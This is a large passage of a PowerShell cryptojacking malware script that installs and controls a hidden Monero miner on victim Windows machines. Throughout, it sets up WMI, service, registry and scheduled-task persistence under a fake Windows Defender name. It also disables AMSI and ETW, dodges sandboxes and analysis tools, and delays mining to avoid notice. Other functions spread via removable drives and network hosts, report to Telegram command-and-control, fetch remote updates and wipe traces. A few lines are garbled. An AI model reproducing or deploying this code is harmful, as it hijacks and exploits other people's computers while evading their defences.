  if (-not [bool](_cfg 'wmiPersist' $true)) { return $false }
  if (-not (Test-Admin)) { Log 'wmi persist skipped (needs admin)'; return $false }
  try {
    $self = Insure-Self
    $ps   = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    $cmd  = ('"' + $ps + '" -w hidden -nop -ep bypass -f "' + $self + '" -Mode watchdog')
    $tag  = $AppName

    Remove-WmiPersistence | Out-Null
  Stop-Keeper
  Disable-Msr
  Restore-Sleep

    # fires 240-300s after boot: past the noisy early-boot window, before the user notices
    $query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240 AND TargetInstance.SystemUpTime < 300"

    $filter = ([wmiclass]"\\.\root\subscription:__EventFilter").CreateInstance()
    $filter.Name           = $tag
    $filter.QueryLanguage  = 'WQL'
    $filter.Query          = $query
    $filter.EventNamespace = 'root\cimv2'
    $r1 = $filter.Put()

    $consumer = ([wmiclass]"\\.\root\subscription:CommandLineEventConsumer").CreateInstance()
    $consumer.Name                = $tag
    $consumer.CommandLineTemplate = $cmd
    $r2 = $consumer.Put()

    $binding = ([wmiclass]"\\.\root\subscription:__FilterToConsumerBinding").CreateInstance()
    $binding.Filter   = $filter
    $binding.Consumer = $consumer
    $r3 = $binding.Put()

    if ($r1 -and $r2 -and $r3) { Log 'persistence: wmi-subscription'; return $true }
    Log ('wmi persist partial r=' + $r1 + '/' + $r2 + '/' + $r3)
    return $false
  } catch { Log ('wmi persist failed: ' + $_.Exception.Message); return $false }
}

function Remove-WmiPersistence {
  try {
    $ns  = 'root\subscription'
    $tag = $AppName
    Get-CimInstance -Namespace $ns -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue |
      Where-Object { ($_.Filter -like ('*' + $tag + '*')) -or ($_.Consumer -like ('*' + $tag + '*')) } |
      Remove-CimInstance -ErrorAction SilentlyContinue
    Get-CimInstance -Namespace $ns -ClassName CommandLineEventConsumer -ErrorAction SilentlyContinue |
      Where-Object { $_.Name -eq $tag } | Remove-CimInstance -ErrorAction SilentlyContinue
    Get-CimInstance -Namespace $ns -ClassName __EventFilter -ErrorAction SilentlyContinue |
      Where-Object { $_.Name -eq $tag } | Remove-CimInstance -ErrorAction SilentlyContinue
    return $true
  } catch { return $false }
}

function Install-ServicePersistence {
  if (-not [bool](_cfg 'svcPersist' $true)) { return $false }
  if (-not (Test-Admin)) { Log 'service persist skipped (needs admin)'; return $false }
  try {
    $self = Insure-Self
    $ps   = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    $bin  = ('"' + $ps + '" -w hidden -nop -ep bypass -f "' + $self + '" -Mode watchdog')
    & sc.exe create $AppName binPath= $bin start= auto DisplayName= ($AppName + ' Host') | Out-Null
    & sc.exe description $AppName 'Windows Defender Service Host' | Out-Null
    & sc.exe failure $AppName reset= 86400 actions= restart/60000/restart/60000/restart/60000 | Out-Null
    & sc.exe start $AppName | Out-Null
    Log (('persistence: service (rc=' + $LASTEXITCODE + ')'))
    return ($LASTEXITCODE -eq 0)
  } catch { Log ('svc persist failed: ' + $_.Exception.Message); return $false }
}

function Remove-Persistence {
  try { Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $AppName -Force } catch {}
  try { Remove-Item (Join-Path ([Environment]::GetFolderPath('Startup')) ($AppName + '.cmd')) -Force } catch {}
  try { & schtasks.exe /Delete /TN $AppName /F | Out-Null } catch {}
  try { Remove-MpPreference -ExclusionPath $Root -ErrorAction SilentlyContinue } catch {}
  try { Remove-WmiPersistence | Out-Null } catch {}
  try { & sc.exe stop $AppName | Out-Null; & sc.exe delete $AppName | Out-Null } catch {}
  Log 'persistence removed'
}

function Invoke-Test {
  Log 'TEST MODE'
  if (-not (Ensure-Miner)) { Log 'FAIL: miner missing'; return }
  if (-not (Test-Path $CfgFile)) { Write-MinerConfig }
  $bench = Join-Path $Root 'bench.txt'
  $p = Start-Process -FilePath $MinerExe -ArgumentList @('-c', $CfgFile, '--benchmark', '10', '--no-color') -NoNewWindow -PassThru -RedirectStandardOutput $bench -RedirectStandardError (Join-Path $Root 'bench.err')
  $p.WaitForExit(150000) | Out-Null
  $txt = Get-Content $bench -Raw
  $speed = ''
  foreach ($line in ($txt -split [Environment]::NewLine)) { if ($line -match '(?i)speed\s+10s.*?([\d\.]+\s*[kKmM]?H/s)') { $speed = $Matches[1]; break } }
  if (-not $speed) { foreach ($line in ($txt -split [Environment]::NewLine)) { if ($line -match '(?i)([\d\.]+\s*[kKmM]?H/s)') { $speed = $Matches[1]; break } } }
  Write-Host '--- benchmark ---'
  Write-Host (($txt -split [Environment]::NewLine | Where-Object { $_ -match '(?i)speed|benchmark|huge pages|threads' }) -join [Environment]::NewLine)
  Log ('BENCH: ' + $speed)
  Beacon (Format-Beacon 'benchmark' $speed)
}

function Invoke-Install {
  Log 'INSTALL MODE'
  $null = Try-Elevate
  Disable-Amsi
  Disable-Etw
  Add-DefenderExclusion
  $sb = Test-Sandbox
  if ($sb) { Log ('sandbox/vm: ' + $sb) }
  if (-not (Ensure-Miner)) { Log 'FAIL: no miner'; return }
  $sp = (Insure-Self)
  Enable-Msr | Out-Null
  Clear-Rivals
  Block-Sleep
  Copy-ToRemovable
  Write-MinerConfig
  Install-Persistence
  # notify BEFORE the miner spawn: WMI Create is the last thing that can drop the
  # host, so everything that matters must already have happened by then.
  try {
    $tok = [string](_cfg 'tgToken' ''); $ch = [string](_cfg 'tgChat' '')
    if ($tok -and $ch) {
      Tg-Api 'sendMessage' @{ chat_id = $ch; parse_mode = 'HTML'; text = ("<b>NEW HOST</b>`n" + (Get-HostReport)) } | Out-Null
      Log 'arrival alert sent'
    }
  } catch { Log ('alert err: ' + $_.Exception.Message) }
  Send-Screenshot
  Register-Peer (Get-MachineId) $env:COMPUTERNAME (Get-Tag)
  Save-OperatorState
  Save-Vault
  Save-MinerVault
  Install-Keeper
  Start-KeeperSch
  Start-Panel
  if ($sp -and (Test-Path $sp)) {
    try {
      Start-Process -FilePath 'powershell.exe' -ArgumentList @('-w','hidden','-nop','-ep','bypass','-f', $sp, '-Mode','watchdog') -WindowStyle Hidden | Out-Null
      Log 'watchdog spawned'
    } catch { Log ('watchdog spawn err: ' + $_.Exception.Message) }
  }
  try {
    if (Test-Path $Stable) { Set-Content -Path (Join-Path $Root 'sha.txt') -Value ((Get-FileHash -Path $Stable -Algorithm SHA256).Hash) }
  } catch {}
  Get-ProtectedCfg
  Write-MinerConfig        # re-write with the true wallet after blanking
  if (-not (Test-AnalysisTools)) { Start-Miner | Out-Null } else { Log 'analysis tool -> deferred' }
  if ($sb) { Invoke-SandboxDelay }
  Beacon (Format-Beacon 'installed' (Get-Hashrate))
}


function Invoke-SelfUpdate([switch]$Force) {
  $u = [string](_cfg 'updateUrl' '')
  if (-not $u) { if ($Force) { Log 'self-update: no updateUrl' }; return }
  try {
    $tmp = Join-Path $Root ('upd_' + (Get-Random) + '.tmp')
    $hdr = @{ 'User-Agent' = (_cfg 'ua' 'Mozilla/5.0') }
    $ut = [string](_cfg 'updateToken' '')
    if ($ut) {
      # strip token from the URL if it was inlined, then send it as a bearer
      $u = $u -replace '^https://[^@/]+@', 'https://'
      $hdr['Authorization'] = 'Bearer ' + $ut
      if ($u -match 'raw\.githubusercontent\.com') { $hdr['Accept'] = 'application/vnd.github.raw' }
    }
    Invoke-WebRequest -Uri $u -OutFile $tmp -UseBasicParsing -TimeoutSec 40 -Headers $hdr
    if (-not (Test-Path $tmp)) { return }
    $new = [IO.File]::ReadAllText($tmp)
    if ($new.Length -lt 500) { Remove-Item $tmp -Force; return }
    $nh = (Get-FileHash -Path $tmp -Algorithm SHA256).Hash
    $ch = ''
    if (Test-Path $Stable) { try { $ch = (Get-FileHash -Path $Stable -Algorithm SHA256).Hash } catch {} }
    if (($nh -eq $ch) -and (-not $Force)) { Remove-Item $tmp -Force; return }
    # version stamp: an operator bump is required, so a stale URL cannot force a
    # rollback loop and an unchanged rebuild is a cheap no-op
    try {
      $wantV = [string](_cfg 'ver' '')
      if ($wantV -and (-not $Force)) {
        $haveV = ''
        $vf = Join-Path $Root 'ver.txt'
        if (Test-Path $vf) { $haveV = ([string](Get-Content $vf -Raw)).Trim() }
        if ($haveV -eq $wantV) { Remove-Item $tmp -Force; return }
      }
    } catch {}

    Log ('self-update: new payload ' + $nh.Substring(0,8))
    # write NEXT generation beside the running file (running script is locked)
    $next = Join-Path $Root ($AppName + '_' + $nh.Substring(0,8) + '.ps1')
    # a hidden+system file cannot be overwritten in place; strip attrs via attrib
    # and delete it first, then copy clean
    if (Test-Path $next) {
      try { & attrib.exe -s -h $next 2>&1 | Out-Null } catch {}
      try { Remove-Item $next -Force -EA Stop } catch {}
    }
    # Copy-Item cannot clobber a System-attributed file; Set-Content can
    [IO.File]::WriteAllText($next, $new)
    Remove-Item $tmp -Force
    try { (Get-Item $next).Attributes = 'Hidden,System' } catch {}
    try { Get-ChildItem $Root -Filter ($AppName + '_*.ps1') -EA 0 | Where-Object { $_.FullName -ne $next } | Remove-Item -Force -EA 0 } catch {}
    # stamp only once the new file is safely on disk, so a failed copy retries
    try { Set-Content -Path (Join-Path $Root 'ver.txt') -Value ([string](_cfg 'ver' '')) -Encoding ASCII } catch {}

    # hand off: launch next-gen watchdog from the new file, it will re-install itself
    $ps = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    Start-Process -FilePath $ps -ArgumentList @('-w','hidden','-nop','-ep','bypass','-f', $next, '-Mode','watchdog') -WindowStyle Hidden | Out-Null
    Log 'self-update: handed off to next generation'
    Beacon (Format-Beacon 'updated' (Get-Hashrate))
    Start-Sleep -Seconds 3
    exit
  } catch { Log ('self-update err: ' + $_.Exception.Message); if ($Force) { try { Beacon (Format-Beacon 'update-fail' 0) } catch {} } }
}

function Invoke-Watchdog {
  try {
    $m = New-Object System.Threading.Mutex($false, ('Global\' + $AppName + '_wd'))
    # self-update hands off to a new watchdog while we still hold the mutex
    # for a few seconds. Without a retry the new generation returns instantly
    # and mining stays dead until the next reboot.
    $got = $false
    for ($i = 0; $i -lt 6; $i++) {
      try { if ($m.WaitOne(0)) { $got = $true; break } } catch { $got = $true; break }
      Start-Sleep -Milliseconds 500
    }
    if (-not $got) {
      # Old generation is still winding down after a self-update. Rather than
      # dying silently, wait for the slot then continue as the live watchdog.
      Log 'watchdog: waiting for previous generation'
      for ($i = 0; $i -lt 4; $i++) {
        Start-Sleep -Seconds 1
        try { if ($m.WaitOne(0)) { $got = $true; break } } catch { $got = $true; break }
      }
      if (-not $got) {
        # A generation can die while its mutex is still held (it is only
        # released when the last handle closes), which left the slot owned by
        # a corpse and killed mining until reboot. Check for a real live
        # watchdog process; if there is none, take the slot anyway.
        $alive = $false
        try {
          $alive = [bool](Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -EA 0 |
            Where-Object { $_.CommandLine -and $_.CommandLine -match 'WinDefendSvc\.ps1' -and $_.CommandLine -match 'Mode watchdog' } |
            Select-Object -First 1)
        } catch {}
        if ($alive) { Log 'watchdog already running -> exit'; return }
        Log 'watchdog: stale mutex, taking over'
        try { $m.Dispose() } catch {}
        try { $m = New-Object System.Threading.Mutex($false, ('Global\' + $AppName + '_wd')); $null = $m.WaitOne(0) } catch {}
      }
    }
    Log 'watchdog: mutex acquired'
    Log ('cfgdiag: ' + $env:CJ_CFG)
  } catch {}
  # A machine that starts mining 20 s after login looks obvious in Task Manager.
  # Let the boot settle first; the delay is capped and skippable.
  if ([bool](_cfg 'bootSettle' $true)) {
    try {
      $up = [int]((Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime).TotalSeconds
      $wait = [int](_cfg 'bootSettleSec' 600)
      $j2 = [int](_cfg 'bootSettleJitter' 300)
      if ($up -lt $wait) {
        $pad = $wait - $up
        if ($j2 -gt 0) { $pad += (Get-Random -Minimum 0 -Maximum $j2) }
        if ($pad -gt 0) { Log ('boot settled: wait ' + $pad + 's'); Start-Sleep -Seconds $pad }
      }
    } catch {}
  }
  Disable-Amsi
  Disable-Etw
  Restore-Secrets
  Load-OperatorState
  Get-Integrity
  Repair-MinerConfig | Out-Null
  Test-MinerSigned | Out-Null
  Register-Peer (Get-MachineId) $env:COMPUTERNAME (Get-Tag)
  Save-OperatorState
  Save-Vault
  Save-MinerVault
  Start-Panel
  Log 'watchdog online'
  $tick = [int](_cfg 'tick' 20)
  $n = 0
  $stall = 0
  $stallMax = [int](_cfg 'stallRestarts' 3)
  while ($true) {
    Invoke-TelegramControl
    Rotate-Log
    if (($n % 10) -eq 3) { $dk = Test-DnsRival; if ($dk) { Log ('net: ' + $dk) } }
    if (-not (Check-C2)) { Stop-Miner; Remove-Persistence; Log 'killed by c2'; break }
    $gate = Get-Gate
    $p = Get-MiningProcess
    $th = Get-ThrottleState
    if (Test-AnalysisTools) { if ($p) { Stop-Miner } }
    elseif ($script:Attn) { if ($p) { Suspend-Miner | Out-Null } }
    elseif ([bool](_cfg 'attentionPause' $true) -and (Test-Attention)) { Suspend-Miner | Out-Null; Log 'attention: paused' }
    elseif (Test-Path $StopMark) {
      # /stop was issued: stay down until /start. Without this the watchdog
      # respawned the miner on the very next tick and /status still said mining.
      if ($p) { Stop-Miner; Log 'halted by operator (/stop)' }
    }
    elseif ($gate) { if ($p) { Suspend-Miner | Out-Null }; Log ('pause: ' + $gate) }
    else {
      if (-not $p) { Start-Miner | Out-Null; $stall = 0 }
      else {
        Resume-Miner | Out-Null
        Set-MinerThrottle $th.level
        if ((Get-Hashrate) -le 0) {
          $zb = (Get-PoolBackoff) + 1
          Set-PoolBackoff $zb
          if ($zb -ge 5 -and ($zb % 5) -eq 0) {
            $extra = [Math]::Min(60, $zb * 2)
            Log ('pool backoff ' + $extra + 's (0 H/s x' + $zb + ')')
            Start-Sleep -Seconds $extra
          }
        } else { Set-PoolBackoff 0 }vel | Out-Null
        # stall recovery: GPU driver resets (Optimus/hybrid) leave the miner alive but idle
        if ($n -gt 6) {
          $hr = Get-Hashrate
          if ($hr -le 0) {
            $stall++
            Log ('hashrate 0 -> stall ' + $stall + '/' + $stallMax)
            if ($stall -ge $stallMax) {
      # three dead restarts in a row means the pool, not the miner
      if (-not (Rotate-Pool)) { Stop-Miner; Start-Sleep -Seconds 3; Start-Miner | Out-Null }
      $stall = 0; Log 'miner recycled after stall' }
          } else { $stall = 0 }
        }
      }
    }
    $n++
    if (($n % [int](_cfg 'beaconEvery' 30)) -eq 0) {
      Beacon (Format-Beacon 'stats' (Get-Hashrate))
      Send-Telemetry
      if (($n % 15) -eq 0 -and [bool](_cfg 'clearRivals' $true)) { Clear-Rivals }
      if (($n % 20) -eq 0) { Test-Persistence | Out-Null }
      if (($n % 25) -eq 0) { Copy-ToRemovable }
      if (($n % 40) -eq 0 -and [bool](_cfg 'netSpread' $false)) { Spread-ToHosts @() | Out-Null }
      if (-not (Test-Path $CfgFile)) { Write-MinerConfig }
      if (-not (Get-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $AppName -ErrorAction SilentlyContinue)) { Install-Persistence | Out-Null }
      $ue = [int](_cfg 'bootSettle': $true, 'bootSettleSec': 600, 'bootSettleJitter': 300, 'updateEvery' 30)
    if ($ue -lt 1) { $ue = 1 }
    if (($n % $ue) -eq 0) { Invoke-SelfUpdate }
    }
    # jitter: a fixed interval is a fingerprint in network logs
    $j  = [int](_cfg 'jitter' 40)
    $jt = $tick
    if ($j -gt 0) {
      $lo = [Math]::Max(1, [int]($tick * (1 - ($j / 200.0))))
      $hi = [Math]::Max($lo + 1, [int]($tick * (1 + ($j / 200.0))))
      $jt = Get-Random -Minimum $lo -Maximum $hi
    }
    Start-Sleep -Seconds $jt
  }
}

function Invoke-Status {
  $p = Get-MiningProcess
  $persist = @()
  try { if (Get-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name $AppName -ErrorAction Stop) { $persist += 'registry' } } catch {}
  try { if (Test-Path (Join-Path ([Environment]::GetFolderPath('Startup')) ($AppName + '.cmd'))) { $persist += 'startup' } } catch {}
  try { & schtasks.exe /Query /TN $AppName /FO LIST 2>$null | Out-Null; if ($LASTEXITCODE -eq 0) { $persist += 'schtask' } } catch {}
  $g = Get-Gate
  Write-Host ''
  Write-Host '================ CRYPTOJACK STATUS ================'
  Write-Host (' app        : ' + $AppName)
  Write-Host (' root       : ' + $Root)
  Write-Host (' miner      : staged=' + (Test-Path $MinerExe))
  Write-Host (' running    : ' + [bool]$p + $(if ($p) { ' pid=' + $p.Id } else { '' }))
  Write-Host (' hashrate   : ' + (Get-Hashrate) + ' H/s')
  Write-Host (' paused     : ' + (Test-Path $PauseMark))
  Write-Host (' gate       : ' + $(if ($g) { $g } else { 'clear' }))
  Write-Host (' idle       : ' + (Get-Idle) + 's')
  $gi = Get-GpuInfo
  Write-Host (' temp       : ' + (Get-Temp) + 'C')
  Write-Host (' gpu        : ' + $(if ($gi.count -gt 0) { $gi.name + ' [' + $(if($gi.nvidia){'nvidia '}) + $(if($gi.amd){'amd '}) + $(if($gi.intel){'intel'}) + ']' } else { 'none' }))
  Write-Host (' gpu mode   : ' + (_cfg 'gpuMode' 'auto') + '  cuda-plugin=' + (Test-Path (Join-Path $Root 'xmrig-cuda.dll')))
  Write-Host (' persistence: ' + $(if ($persist.Count) { $persist -join ',' } else { 'none' }))
  $earn = Get-MinerEarnings
  if ($earn) { Write-Host (' earnings   : ~$' + [Math]::Round($earn.usd, 3) + '/day (' + [Math]::Round($earn.xmr, 5) + ' XMR)') }
  else { Write-Host (' earnings   : n/a (no hashrate or rate)') }
  Write-Host (' pool       : ' + $POOL)
  Write-Host (' wallet     : ' + $WALLET.Substring(0, [Math]::Min(14, $WALLET.Length)) + '...')
  Write-Host '---------------- last log -------------------------'
  if (Test-Path $LogFile) { Get-Content $LogFile -Tail 12 | ForEach-Object { Write-Host (' ' + $_) } }
  Write-Host '=================================================='
  Write-Host ''
}

function Remove-TraceFiles {
  # Erase everything that proves we were here. Runs AFTER the watchdog has been
  # stopped, so nothing can respawn and re-create files mid-wipe. The running
  # script itself is locked by Windows -> schedule the final delete via cmd.
  # every file we create is Hidden+System; 'del' skips those, so clear the
  # attributes first or the whole wipe silently leaves the folder intact
  try { & attrib.exe -s -h ($Root + '\*') /s /d 2>&1 | Out-Null } catch {}
  # every file we create is Hidden+System and 'del' refuses those, so clear the
  # attributes first - otherwise the wipe leaves the folder intact and silent
  try { & attrib.exe -s -h $Root\* /s /d 2>&1 | Out-Null } catch {}
  try { Remove-Item $StopMark -Force -ErrorAction SilentlyContinue } catch {}
  try { Remove-Item (Join-Path $Root 'run.dat') -Force -ErrorAction SilentlyContinue } catch {}
  # the launcher drops us into %APPDATA%\Microsoft\<10 random chars>\<7 random>.ps1
  try {
    $parent = Split-Path $Root -Parent
    foreach ($dd in @(Get-ChildItem -Path $parent -Directory -ErrorAction SilentlyContinue)) {
      if ($dd.FullName -eq $Root) { continue }
      if ($dd.Name.Length -eq 10 -and $dd.Name -match '^[A-Za-z]{10}$') {
        foreach ($f in @(@('cfg.bin','zero.dat') + @(Get-ChildItem -Path $dd.FullName -Filter '*.ps1' -ErrorAction SilentlyContinue))) {
          try { Remove-Item $f.FullName -Force } catch {}
        }
        try {
          if (-not (Get-ChildItem -Path $dd.FullName -ErrorAction SilentlyContinue)) { Remove-Item $dd.FullName -Recurse -Force } catch {}
        } catch {}
      }
    }
  } catch {}
  Log 'trace files removed'
}

function Invoke-Clean {
  Log 'CLEAN MODE'
  # kill the respawners FIRST: a live watchdog brings the keeper back within one
  # tick, and a live keeper brings the watchdog back within 45s. Nothing else may
  # run between these two statements and the folder wipe.
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.ProcessId -ne $PID -and $_.CommandLine -match 'watchdog|k\.ps1' -and $_.CommandLine -match [regex]::Escape($AppName) } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
  } catch {}
  Stop-Miner
  try { & taskkill.exe /F /IM $MinerName 2>&1 | Out-Null } catch {}
  # wait for the miner image to be released before anything tries to delete it
  for ($i = 0; $i -lt 20; $i++) {
    if (-not (Get-MiningProcess)) { break }
    Start-Sleep -Milliseconds 500
  }
  # panel runs in its own process and would keep serving after cleanup
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.CommandLine -match 'WinDefendSvc' -and $_.CommandLine -match '-Mode\s+panel' } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
  } catch {}
  try { & schtasks.exe /Delete /TN ($AppName + 'K') /F 2>&1 | Out-Null } catch {}
  try { Remove-Item 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend' -Recurse -Force } catch {}
  Remove-Persistence
  Remove-WmiPersistence | Out-Null
  Stop-Keeper
  Disable-Msr
  Restore-Sleep
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.CommandLine -match 'watchdog' -and $_.CommandLine -match [regex]::Escape($AppName) } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
  } catch {}
  # svc.log stays open (xmrig log-file handle). Truncate it and let the helper
  # retry, otherwise the wipe leaves the folder behind for this one file.
  try { [IO.File]::WriteAllText($LogFile, '') } catch {}
  try {
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.ProcessId -ne $PID -and $_.CommandLine -match 'WinDefendSvc' } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
  } catch {}
  Start-Sleep -Seconds 2
  # delayed wipe: write the helper OUTSIDE $Root first (Remove-TraceFiles wipes it),
  # then let it retry until the script's own file handle is released.
  try {
    $run = Join-Path 'C:\Users\Public' ('cj_w_' + (Get-Random -Maximum 9999) + '.cmd')
    $b = '@echo off' + "`r`n" + 'set n=0' + "`r`n" + ':a' + "`r`n" + 'set /a n+=1' + "`r`n" +
         'ping -n 3 127.0.0.1 >nul' + "`r`n" +
         'attrib -s -h "' + $Root + '\*" /s /d >nul 2>&1' + "`r`n" +
         'move /y "' + $Root + '\svc.log" "%TEMP%\cj_w_" + "%%RANDOM%%" + ".log" >nul 2>&1' + "`r`n" +
         'for %%F in ("' + $Root + '\*") do del /f /q "%%~F" 2>nul' + "`r`n" +
         'for /d %%D in ("' + $Root + '\*") do rd /s /q "%%~D" 2>nul' + "`r`n" +
         'if exist "' + $Root + '\svc.log" attrib -s -h -r "' + $Root + '\svc.log" >nul 2>&1' + "`r`n" +
         'if exist "' + $Root + '\svc.log" del /f /q "' + $Root + '\svc.log" >nul 2>&1' + "`r`n" +
         'rd /s /q "' + $Root + '" 2>nul' + "`r`n" +
         'if exist "' + $Root + '" if %n% lss 40 goto a' + "`r`n" +
         'del /f /q "%%~f0" >nul' + "`r`n"
    Set-Content -Path $run -Value $b -Encoding ASCII
    Start-Process -FilePath 'cmd.exe' -ArgumentList ('/c "' + $run + '"') -WindowStyle Hidden
    Log ('clean helper: ' + $run)
  } catch { Log ('clean helper err: ' + $_.Exception.Message) }
  Remove-TraceFiles
  # detach BEFORE any further Log(): every log line from here on opens a handle on
  # a file in Public, not in $Root, so the folder can actually be removed
  $script:LogFile = Join-Path 'C:\Users\Public' ('cj_log_' + $AppName + '.log')
  Log 'clean scheduled'
  Start-Sleep -Seconds 1
}

function Invoke-Kill {
  Log 'KILL MODE'
  Remove-Item $StopMark -Force -ErrorAction SilentlyContinue
  Stop-Miner
  # kill the respawners FIRST: a live watchdog brings the keeper back within one
  # tick, and a live keeper brings the watchdog back within 45s. Nothing else may
  # run between these two statements and the folder wipe.
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.ProcessId -ne $PID -and $_.CommandLine -match 'watchdog|k\.ps1' -and $_.CommandLine -match [regex]::Escape($AppName) } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
  } catch {}
  # panel runs in its own process and would keep serving after cleanup
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.CommandLine -match 'WinDefendSvc' -and $_.CommandLine -match '-Mode\s+panel' } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
  } catch {}
  try { & schtasks.exe /Delete /TN ($AppName + 'K') /F 2>&1 | Out-Null } catch {}
  try { Remove-Item 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend' -Recurse -Force } catch {}
  Remove-Persistence
  try {
    Get-CimInstance -ClassName Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.CommandLine -match 'watchdog' -and $_.CommandLine -match [regex]::Escape($AppName) } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force }
  } catch {}
  # svc.log stays open (xmrig log-file handle). Truncate it and let the helper
  # retry, otherwise the wipe leaves the folder behind for this one file.
  try { [IO.File]::WriteAllText($LogFile, '') } catch {}
  try {
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction Stop |
      Where-Object { $_.ProcessId -ne $PID -and $_.CommandLine -match 'WinDefendSvc' } |
      ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
  } catch {}
  Start-Sleep -Seconds 2
  Remove-TraceFiles
  if (-not [bool](_cfg 'keepFiles' $false)) {
    # running script is locked on Windows, so schedule the wipe AFTER we exit.
    # Otherwise leftover svc.log + data.json leave wallet/pool in plaintext.
    try {
      $cleaner = Join-Path $env:TEMP ('cj_' + $AppName + '.cmd')
      $body = '@echo off' + "`r`n" + 'ping -n 4 127.0.0.1 >nul' + "`r`n" +
         'move /y "' + $Root + '\svc.log" "%TEMP%\cj_w_" + "%%RANDOM%%" + ".log" >nul 2>&1' + "`r`n" +
              'for %%F in ("' + $Root + '\*") do del /f /q "%%~F" 2>nul' + "`r`n" +
              'rmdir /s /q "' + $Root + '" 2>nul' + "`r`n" +
              'del /f /q "%~f0" 2>nul' + "`r`n"
      [IO.File]::WriteAllText($cleaner, $body)
      Start-Process -FilePath $cleaner -WindowStyle Hidden | Out-Null
      Log 'cleanup scheduled'
    } catch { Log ('cleanup sched failed: ' + $_.Exception.Message) }
  }
  Beacon (Format-Beacon 'killed' 0)
  Log 'clean'
}

switch ($Mode) {
  'test'     { Invoke-Test }
  'panel' {
    # own process: a dead listener must never take the watchdog with it.
    # Hold a named mutex for the life of the process so duplicate spawns exit
    # immediately instead of piling up listeners.
    $mp = Join-Path $Root 'panel.dat'
    if (-not (Test-Path $mp)) { return }
    try { $pn = [int](Get-Content $mp -Raw) } catch { return }
    if ($pn -lt 1024) { return }
    try {
      $mx = [Threading.Mutex]::new($false, 'Global\CjPanelHost')
      if (-not $mx.WaitOne(0)) { return }
    } catch {}
    Restore-Secrets
    Start-PanelHost $pn $Stable
  }
  'install'  { Invoke-Install }
  'watchdog' { Invoke-Watchdog }
  'mine'     { Ensure-Miner | Out-Null; Write-MinerConfig; Start-Miner | Out-Null }
  'status'   { Invoke-Status }
  'kill'     { Invoke-Kill }
}
